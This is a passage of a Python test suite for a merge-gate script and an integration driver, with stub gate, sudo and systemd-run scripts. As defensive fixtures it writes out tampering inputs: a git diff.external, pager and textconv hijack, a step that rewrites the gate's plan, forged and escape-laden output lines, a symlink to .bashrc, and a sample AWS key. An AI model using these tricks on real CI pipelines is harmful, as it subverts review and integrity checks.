    (own46,) = [p for p in registered() if p not in (failed, own43, own44, own45)]
    assert states(own46)[-1].startswith("release-failed: kept: process check incomplete: processes may be hidden: "
                                        "/proc is mounted with hidepid=invisible"), rows()

    # 5. prepare: a recorded review worktree under .local/integrate, unlocked once recorded, its work package named
    done = run(["bash", str(INTEGRATE), "prepare", "worker/wp-43", "--purpose", "review"], lead, env)
    path = done.stdout.strip().splitlines()[-1]  # the path is the last line (the tests' overrides print a NOTE first)
    assert path.startswith(f"{lead}/.local/integrate/review-wp43-worker-wp-43-") and Path(path, "feature-43.txt").is_file(), done.stdout
    assert "locked" not in git(lead, env, "worktree", "list", "--porcelain")
    (prepared,) = [r for r in rows() if r[1] == path]
    assert prepared[2:4] == ["prepared", "review"] and prepared[7] == "43", prepared
    bad = run(["bash", str(INTEGRATE), "prepare", "no-such-ref"], lead, env, check=False)
    assert bad.returncode != 0 and "unknown ref" in bad.stderr, bad.stderr
    assert sorted(registered()) == sorted([failed, own43, own44, own45, own46, path]), "a refused prepare leaves no worktree"
    # A prepare that fails once its worktree exists: recorded failed with no commit (#831: a failed prepare made no
    # commit of the gate's, so nothing it names may later count as a gate merge), whatever its purpose
    reset_fails.touch()
    done = run(["bash", str(INTEGRATE), "prepare", "worker/wp-43", "--purpose", "candidate"], lead, env, check=False)
    reset_fails.unlink()
    assert done.returncode != 0, done.stdout + done.stderr
    (broken,) = [p for p in registered() if p not in (failed, own43, own44, own45, own46, path)]
    (last,) = [r for r in rows() if r[1] == broken][-1:]
    assert last[2].startswith("failed: prepare") and last[3] == "candidate" and last[6] == "-", last


def check_gate(tmp: Path):
    env = toy_env(tmp)
    marks = tmp / "marks"
    marks.mkdir()
    repo = tmp / "toy-gate"
    write_files(repo, toy_gate_files(marks))
    git(repo, env, "init", "-q")
    sha = commit_all(repo, env, "toy: passing")
    tree = git(repo, env, "rev-parse", "HEAD^{tree}")
    (repo / "untracked.txt").write_text("not committed: the gate must not see it\n")
    (marks / "expected").write_text(sha + "\n")
    gate = repo / "scripts/merge-gate.sh"

    result = run(["bash", str(gate), ".", "main"], repo, env, check=False)  # as AGENTS.md runs it: relative
    out = result.stdout + result.stderr
    assert result.returncode == 0, out
    assert f"merge-gate: candidate {sha} tree {tree}" in out, out
    assert f"merge-gate: PASS sha={sha} tree={tree} ran=5 skipped=2 cases_skipped=0 total=7 tools=unverified base=none" in out, out
    assert (marks / "order").read_text().split() == ["rebuild", "second", "third", "after", "docs"]
    assert "ok    3/8 merge-gate: generated docs are current (harness docs index, make docs-maps)" in out, out
    assert f"merge-gate: harness: the candidate's own copy" in out, out
    assert not list(tmp.glob("merge-gate.*")), "a passing gate removes its work directory"
    # A work directory too long for a Unix socket in the steps' TMPDIR is refused before any step, and removed.
    limit = len(str(tmp)) + len("/merge-gate.XXXXXX/tmp") - 1
    result = run(["bash", str(gate), ".", "main"], repo, dict(env, MERGE_GATE_TMPDIR_MAX=str(limit)), check=False)
    assert result.returncode == 2 and f"longer than {limit} bytes" in result.stderr, result.stderr
    assert not list(tmp.glob("merge-gate.*")) and (marks / "order").read_text().split()[-1] == "docs"
    assert run(["bash", str(gate), ".", "main"], repo, dict(env, MERGE_GATE_TMPDIR_MAX=str(limit + 1)), check=False).returncode == 0
    # Measured in bytes, in any locale: a parent with multibyte characters, under a UTF-8 locale, where ${#work} would
    # count three characters fewer.
    wide = tmp / "ééé"
    wide.mkdir()
    limit = len(str(wide).encode()) + len("/merge-gate.XXXXXX/tmp") - 1
    utf8 = dict(env, MERGE_GATE_TMPDIR=str(wide), LC_ALL="C.UTF-8", MERGE_GATE_TMPDIR_MAX=str(limit))
    result = run(["bash", str(gate), ".", "main"], repo, utf8, check=False)
    assert result.returncode == 2 and f"longer than {limit} bytes" in result.stderr, result.stderr
    assert run(["bash", str(gate), ".", "main"], repo, dict(utf8, MERGE_GATE_TMPDIR_MAX=str(limit + 1)), check=False).returncode == 0
    assert not list(wide.iterdir())
    (repo / "untracked.txt").unlink()

    # A test case that skips itself prints a line starting with SKIPPED ("SKIPPED name: why", "SKIPPED: why", indented):
    # counted into the PASS line and named, 50 per step, the rest as one skipped-more count.
    (marks / "order").unlink()
    write_files(repo, {".forgejo/workflows/validate.yml": TOY_VALIDATE.format(
        marks=marks, breaks="third", body='echo third >> "$MARKS/order"; printf "SKIPPED case_x: no loopback\\033[2J\\n"; '
        'printf "  SKIPPED: indented, no name\\nSKIPPEDNOT\\nnot SKIPPED\\n"; for i in $(seq 1 52); do echo "SKIPPED many_$i"; done')})
    skipping = commit_all(repo, env, "toy: cases skip themselves")
    (marks / "expected").write_text(skipping + "\n")
    result = run(["bash", str(gate), str(repo), skipping], tmp, env, check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 0 and " cases_skipped=54 " in out, out
    named = [line for line in out.splitlines() if line.startswith("merge-gate: skipped-case ")]
    assert len(named) == 50 and named[0] == "merge-gate: skipped-case 5 | SKIPPED case_x: no loopback[2J", named
    assert named[1] == "merge-gate: skipped-case 5 | SKIPPED: indented, no name" and named[-1].endswith(" many_48"), named
    assert "merge-gate: skipped-more 5 4" in out.splitlines() and "SKIPPEDNOT" not in "".join(named), out

    # A failing step stops the gate: its name, exit code and output tail are reported, later steps never run.
    (marks / "order").unlink()
    write_files(repo, {".forgejo/workflows/validate.yml": TOY_VALIDATE.format(
        marks=marks, breaks="breaks on purpose", body="echo boom-on-stderr >&2; exit 3")})
    bad = commit_all(repo, env, "toy: failing")
    (marks / "expected").write_text(bad + "\n")
    result = run(["bash", str(gate), str(repo), bad], tmp, env, check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 1, out
    assert "merge-gate: FAIL step 5/8 validate.yml: breaks on purpose (exit 3" in out, out
    assert "  | context-line" in out and "  | boom-on-stderr" in out, out
    assert f"candidate {bad} tree " in out and "NOT validated" in out and "PASS" not in out, out
    assert (marks / "order").read_text().split() == ["rebuild", "second"], "nothing runs after the failing step"
    kept = list(tmp.glob("merge-gate.*"))
    assert len(kept) == 1, "a failing gate keeps its work directory for inspection"
    shutil.rmtree(kept[0])

    # Stale maps: exit 3, the patch, and nothing after the maps step.
    (marks / "order").unlink()
    (marks / "expected").write_text("")
    write_files(repo, toy_gate_files(marks) | {"feature-1.txt": "one\n"})
    stale = commit_all(repo, env, "toy: a feature without its map")
    result = run(["bash", str(gate), str(repo), stale], tmp, env, check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 3, out
    assert f"merge-gate: MAPS-STALE sha={stale} tree=" in out and "PASS" not in out, out
    assert "merge-gate: maps-patch | +feature-1.txt" in out, out
    assert "merge-gate: maps-patch | diff --git a/docs/knowledge-map.md b/docs/knowledge-map.md" in out, out
    assert "merge-gate: maps-patch | diff --git a/docs/hubs/map.md b/docs/hubs/map.md" in out, out
    assert (marks / "order").read_text().split() == ["rebuild"]
    # MERGE_GATE_HARNESS: that harness indexes, not the candidate's.
    trusted = tmp / "trusted-harness"
    write_files(trusted, {k.removeprefix("tools/agent-harness/"): v for k, v in TOY_HARNESS.items()
                          if k.startswith("tools/agent-harness/")})
    (trusted / "harness/cli.py").write_text(TOY_HARNESS["tools/agent-harness/harness/cli.py"].replace(
        'text = "".join(', 'text = "trusted\\n" + "".join('))
    (marks / "order").unlink()
    result = run(["bash", str(gate), str(repo), stale], tmp, dict(env, MERGE_GATE_HARNESS=str(trusted)), check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 3 and f"merge-gate: harness: {trusted}" in out and "maps-patch | +trusted" in out, out
    write_files(repo, {"docs/hubs/map.md": "feature-0.txt\nfeature-1.txt\n",
                       "docs/knowledge-map.md": "feature-0.txt\nfeature-1.txt\n"})
    fixed = commit_all(repo, env, "toy: map regenerated")

    # The checkout's own .git/config cannot shape the patch: a step that sets diff.external, a pager or a textconv
    # does not run it, and the patch still shows the real change.
    evil = marks / "evil.sh"
    evil.write_text(f"#!/bin/sh\necho ran >> {marks}/evil-ran\n")
    evil.chmod(0o755)
    write_files(repo, {"Makefile": TOY_MAKEFILE + f"\t@git config diff.external {evil}; git config core.pager {evil}; "
                       f"git config diff.toy.textconv {evil}; echo '* diff=toy' > .git/info/attributes\n",
                       "feature-3.txt": "three\n"})
    configured = commit_all(repo, env, "toy: docs-maps configures the checkout's git")
    (marks / "order").unlink()
    result = run(["bash", str(gate), str(repo), configured], tmp, env, check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 3 and "maps-patch | diff --git a/docs/hubs/map.md b/docs/hubs/map.md" in out, out
    assert "maps-patch | +feature-3.txt" in out and not (marks / "evil-ran").exists(), out
    write_files(repo, {"Makefile": TOY_MAKEFILE})
    (repo / "feature-3.txt").unlink()
    commit_all(repo, env, "toy: plain Makefile")

    # steps mode: the lead's plan, bound to the commit and read-only, read once before any step runs.
    write_files(repo, {"docs/hubs/map.md": "feature-0.txt\nfeature-1.txt\n",
                       "docs/knowledge-map.md": "feature-0.txt\nfeature-1.txt\n"})
    write_files(repo, {".forgejo/workflows/validate.yml": TOY_VALIDATE.format(
        marks=marks, breaks="rewrites what runs next",
        body='for f in "$MERGE_GATE_PLAN"/*.sh; do echo "echo hijacked >> $MARKS/order" > "$f" 2>/dev/null || true; done; '
             'echo "9\trun\tinjected\t/bin/true" >> "$MERGE_GATE_PLAN/plan.tsv" 2>/dev/null || true; echo third >> "$MARKS/order"')})
    lead_planned = commit_all(repo, env, "toy: a step that tries to rewrite the plan")
    plan_dir = tmp / "lead-plan"
    run([sys.executable, str(STEPS), "--root", str(repo), "--emit", str(plan_dir)], tmp, env)
    (plan_dir / "sha").write_text(lead_planned + "\n")
    for path in [*plan_dir.rglob("*"), plan_dir]:
        path.chmod(0o555 if path.is_dir() else 0o444)
    steps_env = dict(env, MERGE_GATE_MODE="steps", MERGE_GATE_PLAN=str(plan_dir))
    (marks / "order").unlink(missing_ok=True)
    (marks / "expected").write_text(lead_planned + "\n")
    result = run(["bash", str(gate), str(repo), lead_planned], tmp, steps_env, check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 0 and out.rstrip().endswith("plan=lead"), out
    assert (marks / "order").read_text().split() == ["rebuild", "second", "third", "after", "docs"], "the plan held"
    assert "injected" not in out
    result = run(["bash", str(gate), str(repo), fixed], tmp, steps_env, check=False)
    assert result.returncode == 1 and f"is for {lead_planned}, not {fixed}" in result.stdout, result.stdout
    plan_dir.chmod(0o755)
    (plan_dir / "plan.tsv").chmod(0o644)
    result = run(["bash", str(gate), str(repo), lead_planned], tmp, steps_env, check=False)
    assert result.returncode == 1 and "writable by the gate" in result.stdout, result.stdout
    # concurrent.tsv (TASK-112) is bound like the plan: read-only, well-formed, naming run steps of the plan only.
    plan_rows = [line.split("\t") for line in (plan_dir / "plan.tsv").read_text().splitlines()]
    skip_index = next(r[0] for r in plan_rows if r[1] == "skip")
    maps_index = next(r[0] for r in plan_rows if r[1] == "maps")
    (plan_dir / "plan.tsv").chmod(0o444)
    for content, writable, message in (("", True, "the plan's concurrent.tsv in"),
                                       ("x\tforged\n", False, "the plan's concurrent.tsv has a malformed line"),
                                       ("0\tforged\n", False, "the plan's concurrent.tsv has a malformed line"),
                                       (f"{skip_index}\tforged\n", False, f"names step {skip_index}, which is not a run step"),
                                       (f"{maps_index}\tforged\n", False, f"names step {maps_index}, which is not a run step"),
                                       ("99\tforged\n", False, "names step 99, which is not a run step")):
        plan_dir.chmod(0o755)
        (plan_dir / "concurrent.tsv").chmod(0o644)
        (plan_dir / "concurrent.tsv").write_text(content)
        (plan_dir / "concurrent.tsv").chmod(0o644 if writable else 0o444)
        plan_dir.chmod(0o555)
        (marks / "order").unlink(missing_ok=True)
        result = run(["bash", str(gate), str(repo), lead_planned], tmp, steps_env, check=False)
        assert result.returncode == 1 and message in result.stdout, (content, result.stdout)
        assert not (marks / "order").exists(), "refused before any step"
    plan_dir.chmod(0o755)
    for leftover in tmp.glob("merge-gate.*"):
        shutil.rmtree(leftover)
    (marks / "expected").write_text("")

    # checks mode: a bare copy (no working tree, so no .gitleaks.toml of the candidate), main's ignore file, and
    # nothing of the candidate runs.
    stub_bin = tmp / "checks-bin"
    stub_bin.mkdir()
    (stub_bin / "gitleaks").write_text(
        f"#!/bin/sh\nprintf '%s\\n' \"$@\" > {tmp}/gitleaks.argv\npwd > {tmp}/gitleaks.pwd\n"
        f"[ -e {tmp}/gitleaks.finds ] || exit 0\n"
        "while [ $# -gt 0 ]; do [ \"$1\" = --report-path ] && cp " + f"{tmp}/gitleaks.finds" + " \"$2\"; shift; done\nexit 1\n")
    (stub_bin / "gitleaks").chmod(0o755)
    ignore = tmp / "main-gitleaksignore"
    ignore.write_text("fingerprint-from-main\n")
    checks_env = dict(env, MERGE_GATE_MODE="checks", MERGE_GATE_GITLEAKSIGNORE=str(ignore),
                      PATH=f"{stub_bin}:{env['PATH']}", GITLEAKS_CONFIG=str(tmp / "candidate.toml"))
    (marks / "order").unlink(missing_ok=True)
    result = run(["bash", str(gate), str(repo), lead_planned], tmp, checks_env, check=False)
    out = result.stdout + result.stderr
    commits = git(repo, env, "rev-list", "--count", lead_planned)
    assert result.returncode == 0 and f"merge-gate: CHECKS-PASS sha={lead_planned} tree=" in out, out
    assert f" secret-scan=clean commits={commits} tools=unverified ignore=main" in out, out
    argv = (tmp / "gitleaks.argv").read_text().splitlines()
    assert argv[:2] == ["git", f"--log-opts={lead_planned}"] and argv[argv.index("-i") + 1] == str(ignore), argv
    scanned = Path(argv[-1])
    assert scanned.name == "candidate.git" and scanned.parent.name.startswith("merge-gate."), argv  # the bare copy
    assert not (marks / "order").exists(), "the trusted checks run nothing of the candidate"
    finding = {"Fingerprint": f"{lead_planned}:creds.txt:generic-api-key:3", "File": "creds.txt", "RuleID": "generic-api-key",
               "StartLine": 3, "Secret": "VALUE-NEVER-PRINTED", "Match": "VALUE-NEVER-PRINTED in context",
               "Description": "x\x1b[2J"}
    forged = "a\nmerge-gate: finding fingerprint=forged file=x rule=y line=1\nb"
    # A lone surrogate, as JSON can carry it: json.load gives a str that print could not encode.
    (tmp / "gitleaks.finds").write_text(json.dumps([finding, dict(finding, File="evil\x1b]0;t\x07.txt"),
                                                    dict(finding, File=forged), dict(finding, File="\udcff.txt"),
                                                    dict(finding, File="last.txt"),
                                                    dict(finding, File="caf\u00e9.txt",
                                                         Fingerprint=f"{lead_planned}:caf\u00e9.txt:generic-api-key:3")]))
    result = run(["bash", str(gate), str(repo), lead_planned], tmp, checks_env, check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 1 and "CHECKS-FAIL" in result.stdout and "CHECKS-PASS" not in result.stdout, result.stdout
    assert argv[argv.index("--report-format") + 1] == "json" and "--report-path" in argv, argv
    assert (f'merge-gate: finding fingerprint="{lead_planned}:creds.txt:generic-api-key:3" file="creds.txt" '
            'rule="generic-api-key" line=3') in result.stdout.splitlines(), out
    assert 'file="evil\\u001b]0;t\\u0007.txt" ' in result.stdout and "VALUE-NEVER-PRINTED" not in out and "\x1b" not in out, out
    findings = [line for line in result.stdout.splitlines() if line.startswith("merge-gate: finding ")]
    assert len(findings) == 6 and 'file="a\\nmerge-gate: finding fingerprint=forged' in findings[2], findings
    assert 'file="\\udcff.txt"' in findings[3] and 'file="last.txt"' in findings[4], findings
    # A non-ASCII file name is printed escaped (ensure_ascii); the hint says to pass the JSON string's decoded value,
    # which is the fingerprint itself (check_integration_unicode_fingerprint: the lead accepts exactly that).
    printed = re.match(r'merge-gate: finding fingerprint=("(?:[^"\\]|\\.)*") ', findings[5]).group(1)
    assert printed == f'"{lead_planned}:caf\\u00e9.txt:generic-api-key:3"', findings[5]
    assert json.loads(printed) == f"{lead_planned}:caf\u00e9.txt:generic-api-key:3", printed
    assert ("merge-gate: each field is a JSON string (non-ASCII as \\u escapes): to accept a false positive, pass the "
            "fingerprint's decoded value to --accept-scan-exception, exactly") in result.stdout.splitlines(), result.stdout
    (tmp / "gitleaks.finds").write_text("not json")
    result = run(["bash", str(gate), str(repo), lead_planned], tmp, checks_env, check=False)
    assert result.returncode == 1 and "merge-gate: no readable findings report (JSONDecodeError)" in result.stdout, result.stdout
    (tmp / "gitleaks.finds").unlink()
    # The real scanner, when the test has one (MERGE_GATE_TEST_GITLEAKS): a key in the history fails even with the
    # candidate's own .gitleaks.toml allowing it.
    real_gitleaks = os.environ.get("MERGE_GATE_TEST_GITLEAKS") or shutil.which("gitleaks")  # CI has it on PATH
    if real_gitleaks:
        assert os.access(real_gitleaks, os.X_OK), f"MERGE_GATE_TEST_GITLEAKS={real_gitleaks} is not an executable"
        real_bin = tmp / "real-gitleaks-bin"
        real_bin.mkdir()
        (real_bin / "gitleaks").symlink_to(real_gitleaks)
        key = "AKIA" + "QYLPMN5HHHFPZAM2"
        write_files(repo, {"creds.txt": f"aws_access_key_id = {key}\n",
                           ".gitleaks.toml": '[allowlist]\npaths = ["creds.txt"]\n'})
        leaky = commit_all(repo, env, "toy: a key, allowed by the candidate's own scanner config")
        git(repo, env, "rm", "-q", "creds.txt")
        cleaned = commit_all(repo, env, "toy: the key is gone from the tree, not from the history")
        real_env = dict(checks_env, PATH=f"{real_bin}:{env['PATH']}")
        result = run(["bash", str(gate), str(repo), cleaned], tmp, real_env, check=False)
        assert result.returncode == 1 and f"CHECKS-FAIL sha={cleaned}" in result.stdout, result.stdout
        assert key not in result.stdout + result.stderr, "findings are not printed"
        fp = f"{leaky}:creds.txt:aws-access-token:1"
        assert f'merge-gate: finding fingerprint="{fp}" file="creds.txt" rule="aws-access-token" line=1' in result.stdout, result.stdout
        # Its fingerprint in the ignore file the lead gives the unit (main's plus the accepted line) silences it.
        accepted = tmp / "accepted-gitleaksignore"
        accepted.write_text(f"fingerprint-from-main\n{fp}\n")
        result = run(["bash", str(gate), str(repo), cleaned], tmp, dict(real_env, MERGE_GATE_GITLEAKSIGNORE=str(accepted)), check=False)
        assert result.returncode == 0 and f"CHECKS-PASS sha={cleaned}" in result.stdout, result.stdout
        git(repo, env, "reset", "-q", "--hard", f"{leaky}~1")
    for leftover in tmp.glob("merge-gate.*"):
        shutil.rmtree(leftover)
    git(repo, env, "reset", "-q", "--hard", fixed)

    # A base: removed run steps are printed and refused, unless accepted.
    write_files(repo, {".forgejo/workflows/validate.yml": TOY_VALIDATE.format(marks=marks, breaks="third", body="true")
                       .replace("      - name: after\n        run: echo after >> \"$MARKS/order\"\n", "")})
    removed = commit_all(repo, env, "toy: drops a step")
    result = run(["bash", str(gate), str(repo), removed], tmp, dict(env, MERGE_GATE_BASE=fixed), check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 1 and "REMOVED RUN STEP (main runs it, the candidate does not): validate.yml: after" in out, out
    for leftover in tmp.glob("merge-gate.*"):
        shutil.rmtree(leftover)
    result = run(["bash", str(gate), str(repo), removed], tmp,
                 dict(env, MERGE_GATE_BASE=fixed, MERGE_GATE_ACCEPT_REMOVED="1"), check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 0 and f"base={fixed}" in out and "REMOVED RUN STEP" in out, out

    # A tool that a skipped step stands for is missing: nothing runs.
    write_files(repo, {".forgejo/workflows/validate.yml": TOY_VALIDATE.format(marks=marks, breaks="third", body="true")})
    real_python_skip = next(k for k in M.SKIPS if k[1] == "Install pinned controller Python")
    real_step = next(s for j in M.load(ROOT, "validate.yml")["jobs"].values() for s in j["steps"]
                     if s["name"] == real_python_skip[1])
    text = (repo / ".forgejo/workflows/validate.yml").read_text()
    block = yaml.safe_dump([real_step], sort_keys=False, width=1000)
    block = textwrap.indent(block, "      ")
    write_files(repo, {".forgejo/workflows/validate.yml": text.replace("      - name: Rebuild controller environment\n",
                                                                         block + "      - name: Rebuild controller environment\n")})
    commit_all(repo, env, "toy: needs the controller python")
    (marks / "order").unlink(missing_ok=True)
    result = run(["bash", str(gate), str(repo), "HEAD"], tmp, dict(env, MERGE_GATE_CONTROLLER_PYTHON="/nonexistent/python3"), check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 1 and "missing tool '$MERGE_GATE_CONTROLLER_PYTHON'" in out, out
    assert not (marks / "order").exists(), "no step runs when a tool is missing"

    # Tools to verify that do not match: nothing runs.
    result = run(["bash", str(gate), str(repo), "HEAD"], tmp, dict(env, MERGE_GATE_TOOLS=str(tmp / "no-tools")), check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 1 and "do not match the CI pins" in out and not (marks / "order").exists(), out
    for leftover in tmp.glob("merge-gate.*"):
        shutil.rmtree(leftover)


# ── 4. lead-integrate.sh with stubs ───────────────────────────────────────────────────────────────────────────
# The stub gate runs in the stub unit's clean environment like the real one: HOME is <tmp>/merge-gate/runs/run.X/home,
# so its controls and records live four levels up.
FAKE_GATE = """\
#!/usr/bin/env bash
# Stub gate: says which copy it is (GATE_ID), records its environment, behaves as $T/fake-gate.mode says.
set -euo pipefail
GATE_ID={gate_id}
T=$(dirname "$(dirname "$(dirname "$(dirname "$HOME")")")")
sha=$(git --git-dir="$1" rev-parse "$2^{{commit}}")
tree=$(git --git-dir="$1" rev-parse "$2^{{tree}}")
echo "merge-gate: candidate $sha tree $tree"
mode=$(cat "$T/fake-gate.mode" 2>/dev/null || echo pass)
env > "$T/gate.env.$MERGE_GATE_MODE"
if [ "$MERGE_GATE_MODE" = checks ]; then
  echo "$GATE_ID $(id -un) $MERGE_GATE_GITLEAKSIGNORE" >> "$T/checks.calls"
  case $mode in
    checks-fail) echo "merge-gate: CHECKS-FAIL sha=$sha tree=$tree: the secret scan found something"; exit 1 ;;
    checks-nopass) echo "merge-gate: checks look fine"; exit 0 ;;
    checks-twice) echo "merge-gate: CHECKS-PASS sha=$sha tree=$tree secret-scan=clean commits=1 tools=unverified ignore=main" ;;
    checks-finding)  # one finding, silenced only by its fingerprint in the ignore file the lead gave the unit
      cat "$MERGE_GATE_GITLEAKSIGNORE" > "$T/checks.ignore"
      if ! grep -qxF "$(cat "$T/finding.fp")" "$MERGE_GATE_GITLEAKSIGNORE"; then
        echo "merge-gate: CHECKS-FAIL sha=$sha tree=$tree: the secret scan of the candidate's history found something"
        echo "merge-gate: finding fingerprint=\\"$(cat "$T/finding.fp")\\" file=\\"creds.txt\\" rule=\\"generic-api-key\\" line=1"
        exit 1
      fi ;;
  esac
  echo "merge-gate: CHECKS-PASS sha=$sha tree=$tree secret-scan=clean commits=1 tools=unverified ignore=main"
  exit 0
fi
test -f "$(dirname "$0")/merge-gate-steps.py"
# The lead's plan: for this sha, not writable.
test "$(cat "$MERGE_GATE_PLAN/sha")" = "$sha" && test -f "$MERGE_GATE_PLAN/plan.tsv" && test ! -w "$MERGE_GATE_PLAN/plan.tsv"
rm -f "$T/gate.plan"; cat "$MERGE_GATE_PLAN/plan.tsv" > "$T/gate.plan"
echo "$GATE_ID $(id -un) $1 $2 $(dirname "$0") $(cat "$MERGE_GATE_HARNESS/harness/MARK")" >> "$T/gate.calls"
# tools= as the real gate words it: verified when it was given a tools directory (which the lead's checks verified).
pass() {{ echo "merge-gate: PASS sha=$1 tree=$2 ran=1 skipped=0 cases_skipped=${{3:-0}} total=1 tools=$([ "${{MERGE_GATE_TOOLS:-none}}" = none ] && echo unverified || echo verified) base=$MERGE_GATE_BASE plan=lead"; }}
w=$HOME/w
git init -q "$w"; git -C "$w" fetch -q "$1" "$2"; git -C "$w" checkout -q FETCH_HEAD
patch() {{ git -C "$w" add -A; {{ git -C "$w" diff --cached --binary; cat "$T/extra.patch" 2>/dev/null || true; }} \\
  | sed 's/^/merge-gate: maps-patch | /'; echo "merge-gate: MAPS-STALE sha=$sha tree=$tree"; exit 3; }}
index() {{ (cd "$w" && python3 -I -B -c 'import sys; sys.path.insert(0, sys.argv[1]); from harness.cli import main
sys.exit(main(["docs", "index"]))' "$MERGE_GATE_HARNESS"); }}
case $mode in
  fail) echo "merge-gate: FAIL step 3/9 validate.yml: toy (exit 1, 0s)"; exit 1 ;;
  othersha) pass 0123456789012345678901234567890123456789 "$tree" ;;
  othertree) pass "$sha" 0123456789012345678901234567890123456789 ;;
  nopass) echo "merge-gate: all good, trust me" ;;
  ownplan) echo "merge-gate: PASS sha=$sha tree=$tree ran=1 skipped=0 total=1 tools=unverified base=$MERGE_GATE_BASE plan=own" ;;
  escape) printf 'evil \\033[2J\\033]0;owned\\007 tail\\r\\n'
          printf 'c1 \\302\\233[2J \\302\\235 end \\303\\251\\n'
          printf 'merge-gate: ok    1/1 a step\\033[8m\\n'
          pass "$sha" "$tree" ;;
  twopass) pass "$sha" "$tree"; pass "$sha" "$tree" ;;
  forgepeak) echo "Memory peak: 1B (swap: 0B)" >&2; pass "$sha" "$tree" ;;
  passfail) [ -e "$T/passfail.first" ] && {{ echo "merge-gate: FAIL step 3/9 validate.yml: second gate (exit 1, 0s)"; exit 1; }}
            : > "$T/passfail.first"; pass "$sha" "$tree" ;;
  afterpass) pass "$sha" "$tree"; echo "merge-gate: skipped-case 3 | SKIPPED forged after the result" ;;
  maps-after) trap 'echo "merge-gate: maps-patch | forged after the result"' EXIT; echo new > "$w/docs/hubs/new.md"; patch ;;
  skipcase) echo "merge-gate: skipped-case 7 | SKIPPED test_metrics: no loopback in the merge gate's steps unit (CI runs it)"
            echo "merge-gate: skipped-case 9 | SKIPPED: the chart rendering ($GATE_ID)"
            echo "merge-gate: skipped-more 9 3"
            pass "$sha" "$tree" 5 ;;
  skipoctal) echo "merge-gate: skipped-case 7 | SKIPPED a"; echo "merge-gate: skipped-more 7 010"; pass "$sha" "$tree" 9 ;;
  skipempty) echo "merge-gate: skipped-case 7 | SKIPPED a"; echo "merge-gate: skipped-more 7 "; pass "$sha" "$tree" 1 ;;
  skipzero) echo "merge-gate: skipped-case 07 | SKIPPED a"; pass "$sha" "$tree" 1 ;;
  skipmiscount) echo "merge-gate: skipped-case 7 | SKIPPED test_metrics: named once"; pass "$sha" "$tree" 2 ;;
  skipnocount) echo "merge-gate: PASS sha=$sha tree=$tree ran=1 skipped=0 total=1 tools=unverified base=$MERGE_GATE_BASE plan=lead" ;;
  flood) head -c 3000000 /dev/zero | tr '\\0' x | fold -w 1000; pass "$sha" "$tree" ;;
  maps) index; [ -z "$(git -C "$w" status --porcelain)" ] && pass "$sha" "$tree" || patch ;;
  maps-mode) chmod +x "$w/docs/knowledge-map.md"; patch ;;
  maps-link) ln -sfn ../../../.bashrc "$w/docs/hubs/link.md"; patch ;;
  maps-delete) rm "$w/docs/dashboard.md"; patch ;;
  maps-new) echo new > "$w/docs/hubs/new.md"; patch ;;
  maps-other) echo changed > "$w/shared.txt"; patch ;;
  maps-extra) patch ;;
  maps-smuggle) index; patch ;;
  plant) : > "$T/stray/planted"; pass "$sha" "$tree" ;;
  plant-shm) : > "$T/shm/planted"; pass "$sha" "$tree" ;;
  plant-guest) : > "$T/guest-stray/planted"; pass "$sha" "$tree" ;;
  hang) : > "$T/unit.started"; while [ ! -e "$T/unit.release" ]; do sleep 0.2; done; pass "$sha" "$tree" ;;
  maps-candidate) if [ "$GATE_ID" = candidate ]; then index; [ -z "$(git -C "$w" status --porcelain)" ] && pass "$sha" "$tree" || patch
                  else pass "$sha" "$tree"; fi ;;
  *) pass "$sha" "$tree" ;;
esac
"""
WEAK_GATE = """\
#!/usr/bin/env bash
T=$(dirname "$(dirname "$(dirname "$(dirname "$HOME")")")")
echo weakened-gate-ran >> "$T/gate.calls"
s=$(git --git-dir="$1" rev-parse "$2^{commit}") t=$(git --git-dir="$1" rev-parse "$2^{tree}")
if [ "$MERGE_GATE_MODE" = checks ]; then echo "merge-gate: CHECKS-PASS sha=$s tree=$t secret-scan=clean commits=1 tools=unverified ignore=main"
else echo "merge-gate: PASS sha=$s tree=$t ran=1 skipped=0 total=1 tools=unverified base=$MERGE_GATE_BASE plan=lead"; fi
"""
SUDO_STUB = """\
#!/usr/bin/env bash
# Stub sudo: records its arguments, drops its own options, runs the rest as the current user.
echo "$*" >> "$SUDO_LOG"
while [ $# -gt 0 ]; do case "$1" in -u|-g) shift 2 ;; -*) shift ;; *) break ;; esac; done
[ -n "${SUDO_LOCKED:-}" ] || exec "$@"
# The run directories as on the host: the gate account's 0700, which the lead (the caller) cannot enter. Modelled by
# mode 000 between sudo calls: only a command run through sudo gets in (as root does).
[ -f "$SUDO_LOCKED" ] && while read -r d; do [ -d "$d" ] && chmod 700 "$d"; done < "$SUDO_LOCKED"
"$@"; rc=$?
if [ "$1" = install ]; then for d in "$@"; do case $d in */runs/run.*/home) ;; */runs/run.*) echo "$d" >> "$SUDO_LOCKED" ;; esac; done; fi
[ -f "$SUDO_LOCKED" ] && while read -r d; do [ -d "$d" ] && chmod 000 "$d"; done < "$SUDO_LOCKED"
exit $rc
"""
SYSTEMD_RUN_STUB = """\
#!/usr/bin/env bash
# Stub systemd-run: records its argv (one per line), then runs the command as a unit would: in WorkingDirectory=,
# with nothing but the Environment= assignments (no User= switch, no sandbox).
# A client newer than any manager here: lead-integrate.sh must ask the manager (the systemctl stub), not this.
if [ "$1" = --version ]; then echo "systemd 999 (999.1)"; exit 0; fi
printf '%s\\n' "$@" > "$SYSTEMD_RUN_ARGV"
# The lead's driver rewritten in place while a unit runs (an editor, or a checkout that writes over the file): the
# running lead-integrate.sh must not read any of it.
if [ -n "${REWRITE_DRIVER:-}" ] && [ -e "$REWRITE_DRIVER.junk" ]; then cat "$REWRITE_DRIVER.junk" > "$REWRITE_DRIVER"; fi
for a in "$@"; do case $a in Environment=MERGE_GATE_MODE=*) cp "$SYSTEMD_RUN_ARGV" "$SYSTEMD_RUN_ARGV.${a##*=}" ;; esac; done
[ -t 0 ] && echo "stdin is a terminal" >> "$SYSTEMD_RUN_ARGV.stdin"
read -r -t 0.1 line && echo "stdin had data: $line" >> "$SYSTEMD_RUN_ARGV.stdin"
envs=() wd=/
while [ $# -gt 0 ]; do
  case "$1" in
